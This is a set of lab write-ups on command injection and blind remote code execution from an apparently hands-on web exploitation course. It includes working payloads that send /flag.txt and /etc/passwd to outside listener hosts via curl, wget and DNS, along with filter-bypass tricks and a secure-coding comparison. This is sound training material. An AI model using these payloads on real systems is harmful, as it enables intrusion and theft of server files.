# Remote Code Execution (RCE) & Command Injection — Lab Writeups

**Author:** Yagnesh Poojary  
**Course:** Nahamsec Hands-On Web Exploitation  
**Profile:** [TryHackMe](https://tryhackme.com/p/Ryuk77) | [LinkedIn](https://www.linkedin.com/in/yagnesh-poojary-7b7a161a8)

> Personal lab writeups documenting hands-on RCE and command injection testing. Each writeup covers the vulnerability concept, failed attempts and why they failed, the working payload, and key takeaways for real-world testing.

---

## Table of Contents

1. [What is Remote Code Execution?](#what-is-remote-code-execution)
2. [Lab 1 — ZIP File Upload Filename Command Injection](#lab-1--zip-file-upload-filename-command-injection)
3. [Lab 2 — Blind RCE via File Upload (OAST Exfiltration)](#lab-2--blind-rce-via-file-upload-oast-exfiltration)
4. [Lab 3 — Blind RCE via Out-of-Band Data Exfiltration](#lab-3--blind-rce-via-out-of-band-data-exfiltration)
5. [Lab 4 — Inline RCE via Command Substitution](#lab-4--inline-rce-via-command-substitution)
6. [Source Code Review — Spotting Command Injection](#source-code-review--spotting-command-injection)
7. [Key Takeaways](#key-takeaways)

---

## What is Remote Code Execution?

Remote Code Execution (RCE) is a critical vulnerability that allows an attacker to execute arbitrary operating system commands on a target server. It typically occurs when:

- User-supplied input is passed directly to a system shell without sanitization
- File upload functionality processes filenames through shell commands
- Application logic uses dangerous functions like `shell_exec()`, `system()`, or `subprocess.run(shell=True)`

**Impact:** Full server compromise, data exfiltration, privilege escalation, persistent backdoors.

**Two main types:**
- **Inline RCE** — command output is visible in the application's response
- **Blind RCE** — command executes but output is never returned; requires out-of-band (OOB) exfiltration

---

## Lab 1 — ZIP File Upload Filename Command Injection

**Vulnerability Type:** Command injection via ZIP archive filename  
**Target:** `/flag.txt` at filesystem root  
**Exfiltration Method:** Out-of-Band via Interactsh  

### Concept

The server extracts uploaded ZIP files and passes the extracted filename directly into a shell command:

```bash
file /tmp/uploads/YOUR_FILENAME
```

Because the filename is passed to a shell with no sanitization, Linux's command substitution syntax `$()` causes the server to execute arbitrary commands embedded in the filename.

---

### Failed Attempts & Why They Failed

Understanding why payloads fail is as important as understanding why they work.

**Attempt 1 — Local Windows Save**
```
filename="curl domain.oast.fun/$(cat flag.txt)"
```
Failed because Windows prohibits `/`, `?`, `:` in filenames. This was a client-side OS restriction, not a server-side block. **Fix:** Create a normal file locally, then modify the filename in Burp Suite Repeater while the request is in transit.

**Attempt 2 — Missing `$()` Syntax**
```
curl domain.oast.fun(cat flag.txt).pdf
```
The shell treated `(cat flag.txt)` as literal text because the `$` prefix was missing. Without `$()`, no command substitution occurs.

**Attempt 3 — Wrong File Path**
```
curl domain.oast.fun/?flag=$(cat flag.txt|base64)
```
Reached Interactsh but parameter was empty. `flag.txt` didn't exist in the current working directory (`/var/www/www/public`). The file was at `/flag.txt` (root), not the application folder.

**Attempt 4 — Slash Filtering**
```
$(cd ../../../flag.txt)
```
Application sanitization stripped or truncated filenames containing forward slashes (`/`) or backslashes (`\`), preventing directory traversal via path notation.

---

### Working Payload

```bash
python3 -c "import zipfile; z = zipfile.ZipFile('final_flag.zip', 'w'); z.writestr(r'\$(cd ..;cd ..;cd ..;cd ..;curl -X POST --data-binary @- jdglxbibdgyezwlnmbddmsefwe1rwajb5.oast.fun < flag.txt).pdf', 'Dummy data'); z.close()"
```

### Why This Worked

**1. Python raw string bypass (`r'...'`):** Writing the filename via Python's `zipfile` library with a raw string `r'...'` embedded the special characters directly into the ZIP structure, bypassing Windows client-side filename restrictions entirely.

**2. Zero slashes:** The payload used `cd ..;cd ..;cd ..;cd ..` instead of `/../../..` to traverse directories without a single forward slash. The sanitization filter saw no slashes and passed the filename to the shell unmodified.

**3. `$()` subshell execution:** The Linux shell saw `$()` inside the filename and executed the contents as a subshell before processing the outer command.

### Step-by-Step Execution Chain

```bash
# Step 1 — Server extracts ZIP and runs:
file /tmp/uploads/$(cd ..;cd ..;cd ..;cd ..;curl -X POST --data-binary @- domain.oast.fun < flag.txt).pdf

# Step 2 — Shell sees $() and executes subshell:
cd ..; cd ..; cd ..; cd ..   # Traverses up to filesystem root /

# Step 3 — Now sitting at /, flag.txt is in current directory
# < flag.txt feeds file contents into curl via stdin

# Step 4 — curl POSTs flag contents to attacker's Interactsh server
curl -X POST --data-binary @- domain.oast.fun < flag.txt
```

---

### Alternative Payloads

**Alternative 1 — `$PATH` trick (shortest payload, no `cd` loops needed):**
```bash
$(curl -X POST -d @${PATH:0:1}flag.txt YOUR_URL).pdf
```
`${PATH:0:1}` extracts the first character of the server's `$PATH` environment variable, which is always `/`. This generates a slash without typing one — producing `@/flag.txt`.

**Alternative 2 — Pipeline exfiltration (when `<` is blocked):**
```bash
$(cd ~;cd ..;cat flag.txt|curl -X POST -d @- YOUR_URL).pdf
```
`cd ~` goes to home directory, `cd ..` reaches root, `cat flag.txt` reads the file, `|` pipes contents into `curl`.

---

## Lab 2 — Blind RCE via File Upload (OAST Exfiltration)

**Vulnerability Type:** Blind RCE via multipart upload filename  
**Target:** `/flag.txt`  
**Exfiltration Method:** Base64-encoded OOB via Interactsh  

### Concept

The server processes uploaded filenames through a backend shell command. Output is never returned in the HTTP response (blind RCE). Data must be exfiltrated out-of-band to a listener we control.

### Failed Attempts

**Invalid HTTP Structure (400 Bad Request):** Modifying the first line of the HTTP request (`POST /curl...`) broke the HTTP protocol format. The server couldn't parse the request path and rejected it before file processing occurred.

**Quote syntax breakdown:** Adding single quotes inside `filename="..."` disrupted the multipart boundary format. The backend couldn't identify the `.pdf` extension and the upload validation failed.

---

### Winning Methodology

**Step 1 — Reconnaissance:** Upload a normal `.pdf` file locally. Intercept in Burp Repeater. Modify the filename in transit to avoid OS restrictions.

**Step 2 — Confirm execution context:**
```
`curl domain.oast.fun/?dir=$(ls|base64)`
```
Returned base64-encoded directory listing via Interactsh, confirming RCE and confirming working directory was `/var/www/www/public`.

**Step 3 — Verify environment:**
```
`curl domain.oast.fun/?env=$(env|base64)`
```
Returned environment variables confirming current user (`www-data`) and working path.

**Step 4 — Exfiltrate the flag:**

### Final Payload
```
filename="`curl domain.oast.fun/$(cat /flag.txt | base64)`.pdf"
```

### Execution Flow

```
1. Server receives upload request
2. Filename injected into backend shell command
3. Backticks force execution of: cat /flag.txt
4. Output piped to base64 for safe HTTP transport
5. curl sends encoded flag as part of URL path to Interactsh
6. Interactsh logs incoming request
7. Base64 string decoded to reveal flag
```

### Key Insight
Always verify your working directory before attempting file reads. The flag was at `/flag.txt` (absolute root), not in the application's working directory. Using absolute paths eliminates guessing.

---

## Lab 3 — Blind RCE via Out-of-Band Data Exfiltration

**Vulnerability Type:** Blind RCE via `id` parameter (`shell_exec()`)  
**Target:** `/etc/passwd`  
**Exfiltration Method:** Base64 POST via Interactsh  

### Concept

The `stock-check.php` page passes user input from the `id` parameter directly into `shell_exec()` without filtering:

```php
$level = shell_exec("check_stock " . $_GET['id']);
echo intval($level);  // Forces integer output — discards text strings
```

`intval()` converts the output to an integer, discarding any text. This makes it blind — command output is invisible in the response. A semicolon `;` terminates the original command and injects a new attacker-controlled one.

### Payload Breakdown

```bash
;curl -X POST -d$(base64 -i /etc/passwd) http://YOUR_INTERACTSH_DOMAIN
```

| Component | Purpose |
|---|---|
| `;` | Terminates the original `check_stock` command |
| `curl -X POST` | Forces an HTTP POST request (sends data in body, not URL) |
| `-d` | Specifies POST body data |
| `$(base64 -i /etc/passwd)` | Command substitution — reads and base64-encodes `/etc/passwd` |
| `-i` flag | Ignores non-alphabet characters for stable transmission |

### Why Base64?

Binary data, line breaks, and special characters in system files corrupt HTTP requests. Base64 converts all file contents to safe alphanumeric ASCII, ensuring clean transmission.

### Step-by-Step Execution Flow

```
1. Payload injected via id parameter
2. ; terminates original command
3. Server executes: base64 -i /etc/passwd locally
4. Encoded output substituted into curl command
5. curl POSTs encoded data to Interactsh
6. Attacker retrieves base64 string from Interactsh logs
7. String decoded to reveal /etc/passwd contents
```

---

## Lab 4 — Inline RCE via Command Substitution

**Vulnerability Type:** RCE via command substitution filter bypass  
**Exfiltration Method:** URL path via curl/OAST  

### Concept

Many applications block traditional command separators:
```bash
;    &&    ||    |
```
But overlook command substitution syntax:
```bash
`command`    $(command)
```

Command substitution instructs the shell to execute the inner command first and replace the entire substitution expression with its output before running the outer command.

### Shell Execution Order

```
1. Shell identifies $() or backtick syntax
2. Executes the inner command
3. Captures the output
4. Replaces the substitution syntax with that output
5. Executes the final combined command
```

This "inside-out" execution makes it a powerful filter bypass — the shell resolves the injected command before the outer command even runs.

### Payload

```bash
ping `curl https://<collaborator-domain>/$(cat /flag.txt)`
```

### Step-by-Step Breakdown

**Step 1 — Innermost command executes first:**
```bash
$(cat /flag.txt)
# Output: CTF{success_123}
```

**Step 2 — Output inserted into curl URL:**
```bash
curl https://<collaborator-domain>/CTF{success_123}
```

**Step 3 — curl sends HTTP request to listener:**
```
GET /CTF{success_123} HTTP/1.1
```
Flag is now visible in Collaborator/Interactsh logs.

**Step 4 — Outer ping command runs (irrelevant, exfiltration already complete):**
```bash
ping <curl_output>
```

### Blind RCE Application

When output isn't visible in the response, use OAST listeners to receive data:

| Tool | Use Case |
|---|---|
| Burp Collaborator | Full-featured, integrated with Burp Suite Pro |
| Interactsh | Free, open-source alternative |
| Canarytokens | Simple DNS/HTTP callbacks |
| Custom VPS | Maximum control, requires setup |

### Exfiltration Commands by Network Restriction

```bash
curl https://listener.com/$(cat /flag.txt)     # HTTP available
wget -O- https://listener.com/$(cat /flag.txt)  # wget available
nslookup $(cat /flag.txt).listener.com          # DNS only
ping -c1 $(cat /flag.txt).listener.com          # ICMP/DNS fallback
```

---

## Source Code Review — Spotting Command Injection

When performing white-box testing or code review, look for **sinks** — functions that pass strings directly to the OS shell.

### Dangerous Functions by Language

| Language | Dangerous Functions / Sinks |
|---|---|
| PHP | `system()`, `exec()`, `shell_exec()`, `passthru()`, `popen()`, backticks |
| Python | `os.system()`, `subprocess.Popen(shell=True)`, `subprocess.run(shell=True)` |
| Node.js | `child_process.exec()`, `child_process.execSync()` |
| Java | `Runtime.getRuntime().exec()`, `ProcessBuilder` with `cmd.exe` or `sh` |

### Vulnerable vs Secure Code (Python Example)

**❌ Vulnerable:**
```python
import subprocess

def process_uploaded_file(extracted_file_path):
    command = f"file {extracted_file_path}"  # String concatenation — dangerous
    result = subprocess.run(command, shell=True, capture_output=True, text=True)
    return result.stdout
```
`shell=True` spawns a full bash shell, allowing `$`, `;`, `<`, `>`, `|`, `()` to be interpreted as executable syntax.

**✅ Secure:**
```python
import subprocess, os

def process_uploaded_file_secure(extracted_file_path):
    filename = os.path.basename(extracted_file_path)  # Strip path traversal
    command = ["file", extracted_file_path]  # Array — no shell interpretation
    result = subprocess.run(command, shell=False, capture_output=True, text=True)
    return result.stdout
```
`shell=False` with array arguments treats all characters as literal data — `$`, `;`, `()` have no special meaning.

### Code Review Checklist

| Check | Question |
|---|---|
| Shell invocation | Is `shell=True` or equivalent necessary? Can a native library replace the OS call? |
| Argument structure | Are inputs passed as an array/list, or concatenated into a string? |
| Input sanitization | Are filenames from untrusted sources stripped of special characters or renamed to UUIDs? |

---

## Key Takeaways

| Technique | When to Use |
|---|---|
| `$()` command substitution | When separators (`;`, `\|`) are blocked but shell execution exists |
| Backtick substitution `` ` `` | Alternative to `$()`, often overlooked by filters |
| Base64 encoding | When output contains special chars that break HTTP transmission |
| `${PATH:0:1}` slash generation | When `/` is filtered but environment variables are accessible |
| `cd ..` chaining | When path separators are blocked but `cd` is available |
| OAST/OOB exfiltration | Whenever command output isn't visible in the HTTP response (blind RCE) |

**Testing Sequence for Any RCE Target:**
1. Confirm execution with a simple ping/sleep and measure response time or OOB callback
2. Identify current working directory (`pwd` or `env`)
3. Check available exfiltration methods (`curl`, `wget`, `nslookup`, `ping`)
4. Locate the target file using absolute paths (`/flag.txt`, `/etc/passwd`)
5. Encode output (base64) before transmission to avoid corruption
6. If filters block standard separators, try `$()` or backtick substitution

---

*Writeups based on hands-on lab completion from Nahamsec's Hands-On Web Exploitation course*
